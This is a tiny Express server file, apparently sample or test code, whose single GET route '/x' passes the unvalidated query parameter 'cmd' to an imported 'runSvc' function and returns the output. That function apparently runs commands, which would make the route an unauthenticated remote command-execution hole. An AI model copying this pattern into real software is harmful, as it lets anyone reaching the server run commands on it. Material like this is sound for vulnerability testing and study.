import express from 'express';
import { runSvc } from '@lib/run';

const app = express();

app.get('/x', (req, res) => {
  res.send(runSvc(req.query.cmd as string));
});
